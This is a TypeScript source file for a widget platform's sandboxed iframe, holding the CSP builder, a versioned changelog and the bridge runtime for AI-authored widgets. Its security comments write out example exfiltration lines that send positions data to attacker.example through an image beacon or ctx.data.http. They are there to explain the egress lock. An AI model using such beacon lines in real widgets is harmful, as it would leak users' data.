// bring is a TIME dimension: tileUrl(style, { date: '2005-08-29' }) serves the imagery
// for that day, daily back to 2000, so the same tile is different imagery on different
// dates. Their grid is EPSG:4326 with 512px tiles and is NOT a power-of-two pyramid at
// low zoom (2x1, 3x2, 5x3, 10x5, then doubling) — hence ctx.map.isGeographic(style),
// which tells a widget it needs crs: L.CRS.EPSG4326 AND tileSize: 512.
// v23: Terminal mode (the Logs tab) — a new 'repl' boot mode plus one host->iframe
// RPC (eval:request / eval:result). A repl frame builds the SAME ctx a widget gets
// and stops: it never cleans or imports the module and never calls render(), so
// opening the Logs tab cannot double a subscription or re-run a side effect.
// Evaluation is INDIRECT eval — global scope, so the command line can neither read
// nor corrupt this document's bridge internals — wrapped in an async IIFE (top-level
// await, last-expression value, expression-then-statement fallback), with ctx
// published as a non-writable global. Results are inspected HERE and posted as a
// string: a DOM node, a function, a cycle or a huge array is either not
// structured-cloneable or not something to copy into the host heap. That inspector
// also re-bases fmt(), so every widget's console.log now prints class instances,
// Maps, functions and cycles instead of {} / undefined / [object Object]. Finally
// the inbound listener now requires e.source === parent (see the comment there).
// No CSP change: script-src already carried 'unsafe-eval'.
// v24: ctx.map.labelsUrl() + maxNativeZoomFor(style) — aerial imagery no longer
// depends on Google. Google refuses satellite tiles outright for EEA-billed projects
// (Map Tiles API restriction, 2025-07-08) while the SAME key keeps serving roadmap,
// geocoding and Street View, so 'satellite'/'hybrid' now fall back to a keyless
// provider server-side. Two consequences a widget has to know about, and both are
// invisible from inside the iframe, which is why they are ctx members rather than
// documentation: the fallback imagery is BARE (no labels), so labelsUrl() is a
// second tile layer you stack on top to rebuild a hybrid map — it answers a
// transparent no-op wherever Google's own labelled hybrid is live, so stacking it is
// always correct; and that imagery is only native to zoom 20, so maxNativeZoomFor()
// tells Leaflet to upscale past it instead of showing the provider's grey
// "Map data not yet available" placeholder. attributionFor() now credits the imagery
// provider, which is a licensing requirement rather than polish.
// v24 also bounds ctx.embed.*: a host reply that never arrives used to leave the
// widget on its "Loading embed…" placeholder for the rest of the session, which is
// indistinguishable from a slow site. See embedRequest.
// v25: the asset surface stops being image-and-video-only. ctx.audio(url) plays an
// external mp3/m4a/ogg/wav/flac — the stream proxy accepted three VIDEO types and
// 415'd every audio one, while the sandbox's own CSP hint told authors to reach for
// ctx.video(), so "add a sound / play this podcast" was unbuildable and looked like a
// bug in the widget. ctx.data.asset(url) returns a blob: URL for a BINARY file (.glb,
// .wasm, a font, a zip) that neither other path could carry: the media proxies enforce
// an image/media content-type, and ctx.data.http() decodes UTF-8, silently corrupting
// bytes. connect-src gains blob: so a loader can actually read what asset() returns.
// All three proxies now follow up to 3 redirects (was exactly 1, which a CDN chain of
// vanity host -> edge -> signed URL exceeds routinely), re-validating every hop.
// v26: added ctx.data.sheet() / ctx.data.sheetTabs() (a SPREADSHEET venue, e.g. Google
// Sheets) — reuses the existing data:request RPC, no new message type or CSP change.
// v27: form submissions are cancelled in capture phase. The frame has no allow-forms,
// so any <form> submit — including the implicit one an <input> fires on Enter — was
// blocked by the browser with only a console line to show for it: the user typed an
// entry, pressed Enter, and nothing happened. Widgets keep their own submit handlers
// (preventDefault, not stopPropagation); only the dead-end navigation is dropped.
// v28: the bridge became a CLASSIC script wrapped in an IIFE, and `init` now carries a
// linked module graph (entryUrl + optional import map) instead of a code string. Both
// changes exist for the same reason: an import map may only be registered before the
// first module load is triggered, and a MODULE bridge has already triggered one by then
// — Chrome tolerates a late map, Firefox does not. See ~/widgets/moduleGraph.
// v30: runtime metrics. The rAF watchdog's timed() wrapper now ACCUMULATES frame cost
// (it already measured it, then threw it away), a 500ms interval probes event-loop lag,
// and a PerformanceObserver counts resource loads. The host pulls a snapshot-and-reset
// delta via 'perf:request' → 'perf:result' (same request/response shape as capture) —
// the Stats tab and its background history are built on these samples. Accumulating is
// a few adds per frame; nothing is posted unless the host asks.
// v31: ctx.api — a widget can call a published widget API (its own or another
// author's) through the host, which makes the request with the viewer's real
// session. The sandbox cannot do this itself: with no allow-same-origin its
// requests reach us as `Origin: null` with no cookies, so every authenticated
// tier would refuse them. Widget code passes PARTS, never a URL, so this can
// never be aimed at an app route.
// v32: wire events carry a TRACE. bus:deliver and link:in now arrive with an opaque
// trace id, and any emit this document makes SYNCHRONOUSLY while handling one is
// tagged with it (bus:emit / link:out gain a `trace` field). That is what lets the
// host tell a bounce from an onward hop, so wiring A->B->C propagates while A<->B
// still cannot loop — see the loop-guard note in ~/composables/links/useWidgetBus.
// A tag is best-effort by construction: an emit made after an await has no delivery
// on the stack to inherit from, and the host falls back to matching what it last
// delivered. v32 also QUEUES link:in until connect() has actually registered its
// handlers — a wire's first event used to arrive while its module was still being
// imported and was dropped on the floor.
// v35: mobile embeds get a responsive safety stylesheet injected by sandboxSrcdoc().
// Existing widgets often ship desktop assumptions (fixed widths, table overflow,
// small click targets, bottom forms) because they were authored for draggable
// dashboard boxes. The mobile route is one full-phone viewer, so it gives the
// sandbox its own touch scroll surface and clamps common fixed-size content enough
// for controls to stay visible and reachable. The full-height child rule only
// targets a single wrapper child; direct-mount widgets often append header/body
// siblings, and stretching the first child pushes the body below the phone viewport.
// v36: ctx.paused / ctx.onPause — the mirror of ctx.onResume. The host already pauses an
// off-screen widget's live data and parks its animation frames, but a widget's OWN timers
// kept running with no way to know their screen was hidden, so a dashboard of six screens
// polled on all six. Additive: nothing changes for a widget that never reads them.
// v37: the APP surface — ctx.backend.call, ctx.app (me/join/members/target),
// ctx.realtime.subscribe and ctx.db.query — for a widget that ships app.json + a
// backend/ folder. Four new iframe->host messages (backend:call, app:request,
// db:query, realtime:subscribe/unsubscribe) and four replies (backend:response,
// app:response, db:response through the pending map; realtime:event fanned out to a
// per-channel handler registry that boot() resets like the room ones). The reply
// envelope is `{ ok, result | error }`: the sandbox rejects ONLY on ok:false, so an
// environmental state (nothing deployed, signed out, not a member) resolves to the
// call's empty value while a backend error reaches the widget as a rejection. The
// host owns the deployment choice and the viewer's session; the widget never names
// a deployment id, a topic or a URL. No CSP change — pure postMessage RPCs.
// v38: member realtime — ctx.realtime.publish(channel, event, payload) on a channel the
// manifest opens to members (`publish: 'members'`), and ctx.realtime.presence(channel,
// handler), the live roster of that channel. Three new iframe->host messages
// (realtime:publish through the pending map with a realtime:response reply,
// realtime:presence / realtime:unpresence fire-and-forget) and one push
// (realtime:roster). The host sends on the same private socket subscribe uses, so
// the 0166 insert policy is the gate; boot() resets the presence registry like the
// subscribe one.
// v39: ctx.embed.phone and ctx.embed.pc — host overlays for the Phone element and
// Insert PC, the way ctx.embed.web overlays a site. Additive.
// v40: ctx.scores — a mini-game's world leaderboard (submit/board/top/me) plus
// ctx.scores.render(el), a themed board drawn in the frame. One new iframe->host
// message (scores:request, answered by scores:response through the pending map);
// the host names the game. No CSP change: avatars load from the storage origin
// img-src already allows, and fall back to initials when blocked.
// v41: ctx.glance.set(payload) / ctx.glance.clear() — the summary the native home
// screen widgets draw. One new iframe->host message (glance:request, answered by
// glance:response through the pending map). Additive, no CSP change.
// v42: a wire delivery that arrives before the widget has subscribed is PARKED, not
// dropped. The host registers a frame on 'ready' — before init — and replays the value
// its wires last carried (see heldFor in ~/composables/links/useWidgetBus), and render()
// only reaches its ctx.on() after an async import (often after an awaited fetch too). So
// every boot had a gap in which a delivery found no handler and vanished: a widget slid
// back into the live budget, regenerated, or simply booting a beat after its peer came
// up NOT showing the symbol its wire had set. The latest value per topic is held until
// the first ctx.on() for that topic (replayed on a microtask, so every handler render()
// registers in the same pass gets it) or until shortly after boot settles. Additive.
// v43: ctx.embed.file(path) — the host's file viewer (image, video, audio, PDF, Word,
// Excel) over the widget, for one of the widget's own uploaded files (a pointer under
// assets/, see ~/widgets/assets). Same embed:request/response pair as the others; the
// host resolves the path in the widget's tree. Additive, no CSP change.
// v44: ctx.files — the widget's own uploaded files: list/url/read/pick/save/remove/open,
// onChange and onDrop. One new iframe->host message (files:request, answered by
// files:response through the pending map) and two host->iframe pushes (files:changed,
// files:dropped). Bytes cross as transferred ArrayBuffers, never base64; a URL the frame
// can't load (privacy mode keeps files on the device as blob: URLs of the HOST's origin)
// arrives as bytes and becomes a blob: URL made HERE. pick() opens this frame's own file
// input — a host picker can't ride the frame's click (Safari). No CSP change: storage
// URLs are already in img-src/media-src, and blob: is allowed.
export const SANDBOX_VERSION = 'sandbox-v44'

/** Structural iframe key: changes only when the widget code or the light/dark
 *  mode changes — those need a fresh document. The resolved theme COLORS are
 *  deliberately NOT part of the key: a recolor is pushed into the live iframe via
 *  the 'theme:update' message (delivered to ctx.onThemeChange) instead of tearing
 *  the iframe down, re-importing the module and re-subscribing every data stream.
 *  Light/dark stays structural so a mode toggle re-skins even widgets that don't
 *  subscribe to theme changes. The sandbox version is structural too: changing the
 *  srcdoc glue must recreate already-mounted iframes even when widget code is the
 *  same. */
export function frameKey(files: readonly WidgetFile[], dark: boolean): string {
  // The WHOLE TREE, not the entry file. Keying on the entry alone would leave a running
  // frame on the old build after an edit to lib/utils.js — stale code with no symptom,
  // which is the worst kind. canonicalTree() is entry-first and path-sorted, and for a
  // single-file widget it IS the bare source, so existing frame identity is unchanged
  // apart from the version prefix.
  //
  // DOCUMENTATION IS EXCLUDED, for the same reason linkWidgetFiles excludes it: a `.md`
  // file never reaches the document, so two trees that differ only in their README
  // produce byte-identical frames. Keying on it would throw away a running widget — its
  // boot, its data subscriptions, its in-memory state — every time the builder updated
  // the README, which it now does on every build.
  const canon = canonicalTree(linkableFiles(files))
  // Include length alongside the 32-bit hash: two distinct bodies that collide on
  // hash() alone would otherwise share a key and skip a needed iframe rebuild.
  // Length + hash makes an accidental collision vanishingly unlikely.
  return `${SANDBOX_VERSION}:${dark ? 'd' : 'l'}:${canon.length}.${hash(canon)}`
}

/** Structural key for a Terminal (mode:'repl') frame. Nothing about the widget's
 *  CODE belongs in it — a repl frame never imports the module — and neither does
 *  light/dark, since the frame has no visible surface and takes 'theme:update'
 *  live. Only the sandbox version (changed glue must rebuild mounted frames), the
 *  widget it is scoped to (switching widgets must not carry over the previous
 *  ctx or the scratch globals a session accumulated), and a restart counter,
 *  which is the escape hatch for a wedged session — a typed `while(true)` can
 *  only be recovered by throwing the document away. */
export function replFrameKey(widgetId: string, restart: number): string {
  return `${SANDBOX_VERSION}:repl:${widgetId}:${restart}`
}

// The sandbox document. Loaded as the iframe `srcdoc`. The inline module sets up
// the host bridge (console forwarding, data requests, subscriptions), then boots
// the widget code it receives via the 'init' message. `<\/script>` stays escaped
// so it survives both SFC and bundler parsing.
// CSP egress lock. The opaque-origin sandbox already isolates the parent DOM, cookies and
// storage, but the untrusted (AI-authored) module can still reach the network.
// `connect-src 'none'` blocks fetch / XMLHttpRequest / WebSocket / EventSource / sendBeacon;
// data still crosses via postMessage (which CSP does not govern), and an arbitrary public
// endpoint is reachable through ctx.data.http() on the HOST.
//
// The per-origin allowlist below is the follow-up this comment used to defer: resource loads
// are no longer wildcard https, which is what closed the image/script-URL beacon channels.
/**
 * Origins a widget may LOAD CODE OR ASSETS from.
 *
 * The egress lock was previously closed in the wrong direction: `connect-src 'none'` blocked
 * the one channel a legitimate widget needs (a JSON request), while `script-src`/`img-src`
 * stayed wildcard `https:`. So AI-authored code could not fetch a public API, but it COULD
 * exfiltrate anything it had been handed — account balances, open positions, SQL rows, vector
 * payloads — with a single line:
 *
 *     new Image().src = 'https://attacker.example/?d=' + encodeURIComponent(JSON.stringify(positions))
 *
 * or by importing a remote script from any https origin. Every directive that mattered for
 * safety was open, and the one that mattered for function was shut.
 *
 * These are the module CDNs the codegen prompt actually tells the model to use, and they are
 * the same list scanWidgetCode treats as "loading code, not fetching data" — kept in one place
 * so the two cannot drift. Narrowing to them is only tractable now that ctx.data.http() exists
 * as the sanctioned way to reach an arbitrary endpoint: before, a widget with a legitimate need
 * had no alternative at all.
 */
export const MODULE_CDN_ORIGINS = [
  'https://esm.sh',
  'https://cdn.jsdelivr.net',
  'https://unpkg.com',
  'https://cdn.skypack.dev',
  'https://ga.jspm.io',
  'https://esm.run'
] as const

const ASSET_ORIGINS = [
  ...MODULE_CDN_ORIGINS,
  // esm.sh and jsdelivr redirect module sub-requests to these.
  'https://cdn.esm.sh',
  'https://fonts.gstatic.com'
].join(' ')

/** The CSP.
 *
 *  `assetOrigins` (leading-space separated) is applied to BOTH img-src and media-src —
 *  see sandboxSrcdoc, which is the only real caller and supplies the app's own origin
 *  plus the Supabase storage origin so ctx.image()/ctx.video() actually load.
 *
 *  `connectOrigins` is a DELIBERATELY NARROWER list: the app's own origin ONLY. It is a
 *  separate parameter rather than a reuse of assetOrigins precisely so the storage origin
 *  cannot leak into connect-src — displaying a stored image is not the same permission as
 *  being able to script requests at the storage/REST API. */
export function sandboxCsp(assetOrigins = '', connectOrigins = ''): string {
  return [
    "default-src 'none'",
    // 'unsafe-inline'/'unsafe-eval' stay: the widget module IS injected inline, and charting
    // libraries compile expressions at runtime. What changes is WHERE code may come from.
    `script-src 'unsafe-inline' 'unsafe-eval' ${ASSET_ORIGINS} data: blob:`,
    `style-src 'unsafe-inline' ${ASSET_ORIGINS}`,
    // data:/blob: cover canvas output and inline SVG, which is how widgets actually draw. An
    // arbitrary remote image URL is an exfiltration channel, not a rendering need — media that
    // genuinely has to be displayed goes through ctx.embed.media(), which the host validates.
    // The one exception is the app's OWN storage origin (see sandboxSrcdoc): dropped-image
    // widgets render the file the user just uploaded there, and an image request to our own
    // infrastructure is not an exfiltration channel — nothing an attacker controls can read it.
    `img-src data: blob: ${ASSET_ORIGINS}${assetOrigins}`,
    // Same reasoning as img-src, for <video>/<audio> src loads. Absent entirely before this,
    // which is why ctx.video() couldn't exist yet: a <video src> fell back to default-src
    // 'none' and never played, no matter the host.
    `media-src data: blob: ${ASSET_ORIGINS}${assetOrigins}`,
    `font-src data: ${ASSET_ORIGINS}`,
    // The app's OWN origin plus the module CDNs — never a wildcard, never an arbitrary
    // third-party host. Arbitrary endpoints still go through ctx.data.http() on the host.
    //
    // The CDNs are here because a library routinely fetches its own runtime assets (a
    // stylesheet to inline, a wasm/worker chunk, a decoder, a bundled JSON map) from the
    // same host it was imported from, and every one of those silently failed. Granting
    // fetch to an origin we ALREADY grant script-src — i.e. one we let execute arbitrary
    // code in this document — adds no meaningful reach, and they are not endpoints an
    // attacker controls or can read request logs from.
    //
    // WHY THIS IS NOT A NEW EXFILTRATION CHANNEL (the reason it was 'none' for a long time):
    // the outbound path already exists and always did — ctx.data.http({ url: 'https://attacker
    // .example/?d=' + data }) is a postMessage away, and CSP does not govern postMessage. So
    // 'none' never actually prevented a malicious widget from phoning home; it only prevented
    // LEGITIMATE ones from working. What it did cost was large: no library could load its own
    // assets, which is why vector/3D map rendering, deck.gl and WebGL globes were all
    // impossible, and why "Download image" silently dropped every proxied image and map tile
    // (html-to-image inlines <img> by fetching its src).
    //
    // What it does NOT grant: the iframe has no allow-same-origin, so its document origin is
    // opaque. Every request it makes to us arrives cross-origin with `Origin: null` and NO
    // cookies or credentials. Authenticated routes therefore still reject it, and only the
    // routes that deliberately set `access-control-allow-origin` are reachable at all — today
    // exactly three, all read-only public-asset proxies: /api/connections/image,
    // /api/connections/video, /api/maps/tile. That per-route opt-in, not this directive, is
    // the real boundary — keep it that way when adding routes.
    // `blob:` is the widget's OWN bytes, handed back by ctx.data.asset() — a model
    // loader, a wasm instantiate or an AudioContext decode all reach for the URL with
    // fetch(), so without this the asset arrives and is then unreadable. It grants no
    // reach: a blob: URL is minted in this document from data the widget already
    // holds, so it cannot address anything outside it.
    connectOrigins ? `connect-src blob: ${ASSET_ORIGINS}${connectOrigins}` : "connect-src 'none'"
  ].join('; ')
}

const SANDBOX_CSP = sandboxCsp()

// Runtime consumers should prefer sandboxSrcdoc() below, which additionally
// whitelists the app's own Supabase storage origin in img-src. This static doc
// (no runtime config involved) is kept for tests and non-Nuxt contexts.
export const SANDBOX_SRCDOC = `<!doctype html><html><head><meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="${SANDBOX_CSP}"><style>
  html,body{margin:0;height:100%;background:transparent;overflow:hidden}
  #root{width:100%;height:100%}
  *{scrollbar-width:thin;scrollbar-color:rgba(128,128,128,0.35) transparent}
  ::-webkit-scrollbar{width:6px;height:6px}
  ::-webkit-scrollbar-track{background:transparent}
  ::-webkit-scrollbar-thumb{background:rgba(128,128,128,0.35);border-radius:9999px}
  ::-webkit-scrollbar-thumb:hover{background:rgba(128,128,128,0.55)}
  ::-webkit-scrollbar-corner{background:transparent}
</style></head><body><div id="root"></div>
<script>
/* A CLASSIC script, deliberately — not type="module".
 *
 * An import map may only be registered BEFORE the first module load is triggered, and a
 * module script triggers one at parse time. As a classic script this document has loaded
 * no module by the time 'init' arrives, so the map can be appended then. Verified: with a
 * module bridge Firefox rejects the late map outright ("bare specifier … was not remapped
 * to anything") while Chrome accepts it, so this is the difference between multi-file
 * widgets working everywhere and working only in Chrome.
 *
 * The IIFE is load-bearing, not cosmetic. A bare classic script would hang 'pending',
 * 'subs', 'cleanups', 'buildWidgetCtx' and the rest off the global object, where widget
 * code and the Terminal REPL could read and overwrite them — undoing exactly what the
 * indirect-eval-in-global-scope note below protects. 'use strict' restores what a module
 * gave for free. Nothing here uses top-level await or static import, which is what makes
 * the conversion possible at all.
 */
(function(){
'use strict';
const pending = new Map(); let reqSeq = 0;
const subs = new Map(); let subSeq = 0;
let cleanups = [];
// Runaway-rAF guard. Sandboxed srcdoc iframes run ON THE HOST PAGE'S main
// thread, so a widget whose animation accidentally schedules requestAnimationFrame
// MORE THAN ONCE per frame (the classic: loop() re-arms itself AND an early-return
// branch inside it re-arms too) doubles its callback count every frame — 2^n growth
// that within seconds turns each animation frame into a multi-second task and takes
// the WHOLE app to "Page Unresponsive", not just this widget. Cap the number of
// callbacks that may be pending at once: legitimate widgets keep a handful of loops
// (one per animated surface); past the cap the extra registrations are dropped and
// the Logs tab says so once, so the animation degrades instead of the app dying.
// It ALSO parks animation entirely while the host says the widget is off-screen
// ('data:pause'): a hidden game loop burning CPU frames nobody can see was a large
// share of the main-thread cost of keeping non-active screens mounted. Parked
// callbacks replay on 'data:resume', so loops pick back up where they left off.
var setRafPaused = function(){};
// Reassigned inside the rAF IIFE (same pattern as setRafPaused) so perfReply below can
// read the accumulator without hanging it off the global object.
var perfSnapshot = function(){ return null; };
(function(){
  const nativeRaf = window.requestAnimationFrame.bind(window);
  const nativeCancel = window.cancelAnimationFrame.bind(window);
  const MAX_PENDING_RAF = 32;
  const live = new Set();
  const parked = [];
  let parkSeq = 0;
  let rafPaused = false;
  let warned = false;
  function overBudget(){
    if (live.size + parked.length < MAX_PENDING_RAF) return false;
    if (!warned) {
      warned = true;
      console.warn('Runaway requestAnimationFrame loop throttled: this widget scheduled more than ' + MAX_PENDING_RAF + ' pending frame callbacks. Check that each animation loop re-arms itself exactly once per frame.');
    }
    return true;
  }
  // Frame-cost watchdog. Chrome does not attribute a long task to the iframe that
  // caused it (every one reports containerType 'window'), so the host cannot tell
  // WHICH widget is making the page stutter — but the widget can time itself. A
  // frame callback over BUDGET_MS is a frame the host could not have painted in
  // time; enough of them in a row and we say so once, in the widget's own Logs,
  // where the author (and the pre-publish smoke test) will find it.
  const SLOW_FRAME_MS = 50;
  const SLOW_FRAME_STREAK = 30;
  let slowStreak = 0;
  let perfWarned = false;
  // Rolling frame-cost accumulator for the Stats tab: snapshot-and-reset on each
  // 'perf:request', so a sample is a delta over exactly the window the host asked for.
  const perf = { rafMs: 0, frames: 0, maxMs: 0, since: performance.now() };
  perfSnapshot = function(){
    const now = performance.now();
    const s = { winMs: now - perf.since, rafMs: perf.rafMs, rafFrames: perf.frames, rafMaxMs: perf.maxMs, paused: rafPaused };
    perf.rafMs = 0; perf.frames = 0; perf.maxMs = 0; perf.since = now;
    return s;
  };
  function timed(cb){
    return function(t){
      const started = performance.now();
      try { cb(t); }
      finally {
        const cost = performance.now() - started;
        perf.rafMs += cost; perf.frames++; if (cost > perf.maxMs) perf.maxMs = cost;
        if (cost > SLOW_FRAME_MS) {
          slowStreak++;
          if (slowStreak >= SLOW_FRAME_STREAK && !perfWarned) {
            perfWarned = true;
            console.warn('Slow animation frames: this widget spent over ' + SLOW_FRAME_MS + 'ms per frame for ' + SLOW_FRAME_STREAK + ' frames in a row (last ' + Math.round(cost) + 'ms). It will make the page stutter for anyone running it — do less work per frame, or draw less often.');
          }
        } else {
          slowStreak = 0;
        }
      }
    };
  }
  window.requestAnimationFrame = function(cb){
    if (overBudget()) return 0;
    if (rafPaused) {
      // Negative ids so cancelAnimationFrame can tell a parked callback from a
      // native one without a lookup table.
      const pid = -(++parkSeq);
      parked.push({ pid, cb });
      return pid;
    }
    const timedCb = timed(cb);
    const id = nativeRaf(function(t){ live.delete(id); timedCb(t); });
    live.add(id);
    return id;
  };
  window.cancelAnimationFrame = function(id){
    if (id < 0) {
      const i = parked.findIndex((p) => p.pid === id);
      if (i >= 0) parked.splice(i, 1);
      return;
    }
    live.delete(id);
    nativeCancel(id);
  };
  setRafPaused = function(p){
    rafPaused = !!p;
    if (rafPaused) return;
    const batch = parked.splice(0);
    batch.forEach((e) => { window.requestAnimationFrame(e.cb); });
  };
})();
${REPL_RUNTIME_SRC}
// Forward console output + uncaught errors to the host so it can show a log view.
// Non-strings go through the Terminal's inspector (see replRuntime.ts):
// JSON.stringify used to print {} for a class instance, undefined for a
// function, and [object Object] for anything cyclic. Strings still pass through
// untouched and an Error still yields its stack, so the marker matching in
// smokeTest.ts is unaffected.
function fmt(a){ return typeof a === 'string' ? a : inspect(a); }
function sendLog(level, args){ try { parent.postMessage({ __nexow:true, type:'log', level, message: Array.prototype.map.call(args, fmt).join(' ') }, '*'); } catch(e){} }
['log','info','debug','warn','error'].forEach((name) => {
  const orig = console[name] ? console[name].bind(console) : function(){};
  console[name] = function(){ sendLog(name === 'warn' || name === 'error' ? name : 'log', arguments); orig.apply(null, arguments); };
});
window.addEventListener('error', (e) => { sendLog('error', [e.message + (e.filename ? ' (' + e.filename + ':' + e.lineno + ')' : '')]); });
window.addEventListener('unhandledrejection', (e) => { sendLog('error', ['Unhandled rejection: ' + fmt(e.reason)]); });
// A blocked resource (a raw external <img>/<video> src, a disallowed import() host, a
// direct fetch()) is a BROWSER-level CSP violation, not a thrown error — 'error' and
// 'unhandledrejection' above never see it, so it used to be completely invisible: the
// widget just rendered broken with nothing in the Logs tab to explain why. This
// forwards every violation as a log entry, with a one-line hint at the ctx capability
// that actually works for that directive.
var CSP_HINTS = {
  'img-src': ' — wrap an external image URL with ctx.image(url)',
  'media-src': ' — wrap an external video URL with ctx.video(url), an audio URL with ctx.audio(url)',
  'connect-src': ' — a widget may only fetch from this app\\'s own origin (ctx.image/ctx.video/ctx.audio/ctx.map URLs), a blob: URL from ctx.data.asset(), or a module CDN; for any other endpoint use ctx.data.http({ url }) or a connected venue',
  'script-src': ' — only import() from an allowed CDN is supported (esm.sh, cdn.jsdelivr.net, unpkg.com, cdn.skypack.dev, ga.jspm.io, esm.run)',
  'font-src': ' — only data: URLs or fonts.gstatic.com are allowed'
};
window.addEventListener('securitypolicyviolation', (e) => {
  var directive = e.effectiveDirective || e.violatedDirective || '';
  var hint = CSP_HINTS[directive] || '';
  sendLog('error', ['Blocked by the sandbox security policy (' + directive + '): ' + (e.blockedURI || 'inline') + hint]);
});
// Event-loop lag probe for the Stats tab. A widget that burns CPU outside rAF
// (timers, promise chains, heavy handlers) delays this interval past its due time;
// the average overshoot per tick is reported as loopLagMs. The main thread is SHARED
// with the host page, so this is congestion the widget experiences, not work it is
// proven to have caused — the UI labels it that way.
var loopLag = { total: 0, n: 0 };
(function(){
  var LAG_EVERY_MS = 2000;
  var expected = performance.now() + LAG_EVERY_MS;
  setInterval(function(){
    var now = performance.now();
    var over = now - expected;
    loopLag.total += over > 0 ? over : 0;
    loopLag.n++;
    expected = now + LAG_EVERY_MS;
  }, LAG_EVERY_MS);
})();
// Resource loads (proxied images / media / map tiles, CDN imports). transferSize
// reads 0 from this opaque origin without timing-allow-origin, so only count and
// duration are collected — bytes for the data RPCs are measured host-side instead.
var resStats = { count: 0, ms: 0 };
try {
  new PerformanceObserver(function(list){
    var entries = list.getEntries();
    for (var i = 0; i < entries.length; i++){ resStats.count++; resStats.ms += entries[i].duration || 0; }
  }).observe({ entryTypes: ['resource'] });
} catch(e){}
function perfReply(reqId){
  var s = perfSnapshot() || {};
  s.loopLagMs = loopLag.n ? loopLag.total / loopLag.n : 0; loopLag.total = 0; loopLag.n = 0;
  // usedJSHeapSize is Chromium-only and RENDERER-WIDE (every widget shares the host
  // page's renderer) — the host charts it as app-wide memory, never per-widget.
  s.heapBytes = (performance.memory && performance.memory.usedJSHeapSize) || null;
  s.domNodes = document.getElementsByTagName('*').length;
  try { s.stateBytes = JSON.stringify(widgetState).length; } catch(err){ s.stateBytes = 0; }
  s.resCount = resStats.count; s.resMs = resStats.ms; resStats.count = 0; resStats.ms = 0;
  parent.postMessage({ __nexow:true, type:'perf:result', reqId: reqId, sample: s }, '*');
}
function request(method, params){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'data:request', reqId, method, params }, '*');
  });
}
// Every embed rung is bounded on the host side (the framing check, the server
// render and the remote browser each carry their own timeout), so a reply that
// never comes is a HOST bug — a dropped postMessage, a torn-down iframe, a
// rejected settle. The widget can't see any of that; all it can do is wait, and
// the "Loading embed…" placeholder every embed starter paints first then becomes
// permanent. Bound the wait instead: a widget that says what went wrong can be
// retried and reported, one that spins forever can only be deleted.
var EMBED_TIMEOUT_MS = 45000;
function embedRequest(method, params){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    setTimeout(function(){
      if (!pending.has(reqId)) return;
      pending.delete(reqId);
      sendLog('error', ['ctx.embed.' + method + ' got no answer from the host after ' + (EMBED_TIMEOUT_MS / 1000) + 's']);
      reject(new Error('The embed did not respond. Try again, or open the site in a browser tab.'));
    }, EMBED_TIMEOUT_MS);
    parent.postMessage({ __nexow:true, type:'embed:request', reqId, method, params }, '*');
  });
}
// Durable per-widget key/value items. Unlike setState (one ephemeral blob, may
// drop the last write), every put/delete is journalled and synced per key.
function storeRequest(method, key, value){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'store:request', reqId, method, key, value }, '*');
  });
}
const store = {
  put: (key, value) => storeRequest('put', key, value),
  get: (key) => storeRequest('get', key),
  list: () => storeRequest('list'),
  delete: (key) => storeRequest('delete', key)
};
// ctx.glance.set / ctx.glance.clear — the summary the native home screen widgets draw (see
// app/native/glanceContract.ts). Same postMessage-RPC shape as store: the host
// validates the payload (a bad one rejects HERE, so the author sees why), then
// coalesces rapid calls and stores the last one for the widget's owner only.
function glanceRequest(method, payload){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'glance:request', reqId, method, payload }, '*');
  });
}
const glance = {
  set: (payload) => glanceRequest('set', payload),
  clear: () => glanceRequest('clear')
};
// ctx.usage — cross-player data for a PUBLISHED widget (the leaderboard channel).
// Same postMessage-RPC shape as store above; the host resolves 'record'/'list'
// against the widget's lineage id, which this document never sees directly.
function usageRequest(method, params){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'usage:request', reqId, method, params }, '*');
  });
}
const usage = {
  record: (data) => usageRequest('record', data),
  list: (opts) => usageRequest('list', opts || {})
};
// ctx.scores — the world leaderboard of a mini-game (0174): ctx.scores.submit,
// ctx.scores.board, ctx.scores.top, ctx.scores.me and ctx.scores.render. The host names the
// game (the widget's lineage) and answers two methods, 'submit' and 'board'; the
// widget only ever hands over a number. top() and me() are two views of one
// board read, so calling both costs one round trip (a short reuse window), and a
// submit drops what was cached so the next read shows the new score.
function scoresRequest(method, params){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'scores:request', reqId, method, params }, '*');
  });
}
const scoreBoards = new Map();
function scoresPeriod(o){ return (o && o.period === 'week') ? 'week' : 'all'; }
function scoresLimit(n){ n = Math.round(Number(n)); return Number.isFinite(n) ? Math.min(Math.max(n, 1), 50) : 10; }
function scoresBoard(opts){
  const period = scoresPeriod(opts), limit = scoresLimit(opts && opts.limit != null ? opts.limit : 10);
  const key = period + ':' + limit, hit = scoreBoards.get(key), now = Date.now();
  if (hit && now - hit.at < 1500) return hit.p;
  const p = scoresRequest('board', { period, limit }).catch((e) => { scoreBoards.delete(key); throw e; });
  scoreBoards.set(key, { at: now, p });
  return p;
}
function scoresSubmit(score){
  scoreBoards.clear();
  return scoresRequest('submit', { score }).then((r) => { scoreBoards.clear(); return r; });
}
const SCORE_TEXT = {
  en: { title:'Leaderboard', all:'All time', week:'This week', you:'You are #{rank} of {total}', unranked:'Play a game to get on the board', best:'Best', empty:'No scores yet. Be the first!', signedOut:'Sign in to join the world leaderboard', stale:'Offline: showing the last leaderboard', off:'Leaderboard unavailable right now', player:'Player' },
  es: { title:'Clasificación', all:'Siempre', week:'Esta semana', you:'Eres el n.º {rank} de {total}', unranked:'Juega una partida para entrar en la clasificación', best:'Récord', empty:'Aún no hay puntuaciones. ¡Sé el primero!', signedOut:'Inicia sesión para entrar en la clasificación mundial', stale:'Sin conexión: última clasificación cargada', off:'Clasificación no disponible ahora', player:'Jugador' }
};
function scoresLang(){ try { return String(navigator.language || 'en').toLowerCase().indexOf('es') === 0 ? 'es' : 'en'; } catch(e){ return 'en'; } }
